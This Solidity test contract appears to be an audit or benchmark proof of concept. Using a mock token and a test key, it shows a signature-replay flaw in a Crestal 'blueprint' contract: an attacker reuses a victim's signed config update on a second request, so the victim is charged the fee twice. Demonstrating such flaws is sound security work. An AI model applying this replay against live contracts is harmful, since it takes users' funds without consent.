// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L02_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant FEE = 100 ether;
    string private constant CONFIG = "updated-config";
    string private constant SERVER = "app.crestal.network";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _createAndPickup(address alice, bytes32 pid, string memory proposal)
        private
        returns (bytes32 req)
    {
        vm.prank(alice);
        req = blueprint.createAgentWithToken(pid, proposal, address(0), "server", address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _sign(bytes32 pid) private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        address alice = vm.addr(PK);
        address bob = address(0xB0B);

        _setupPayment();

        mockToken.mint(alice, 10 * FEE);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createAndPickup(alice, pid1, "proposal1");
        bytes32 req2 = _createAndPickup(alice, pid2, "proposal2");

        bytes memory sig = _sign(pid1);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid1, req1, CONFIG, sig);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid1, req2, CONFIG, sig);

        assertEq(mockToken.balanceOf(alice), beforeBal - 2 * FEE, "victim not charged twice");
    }
}
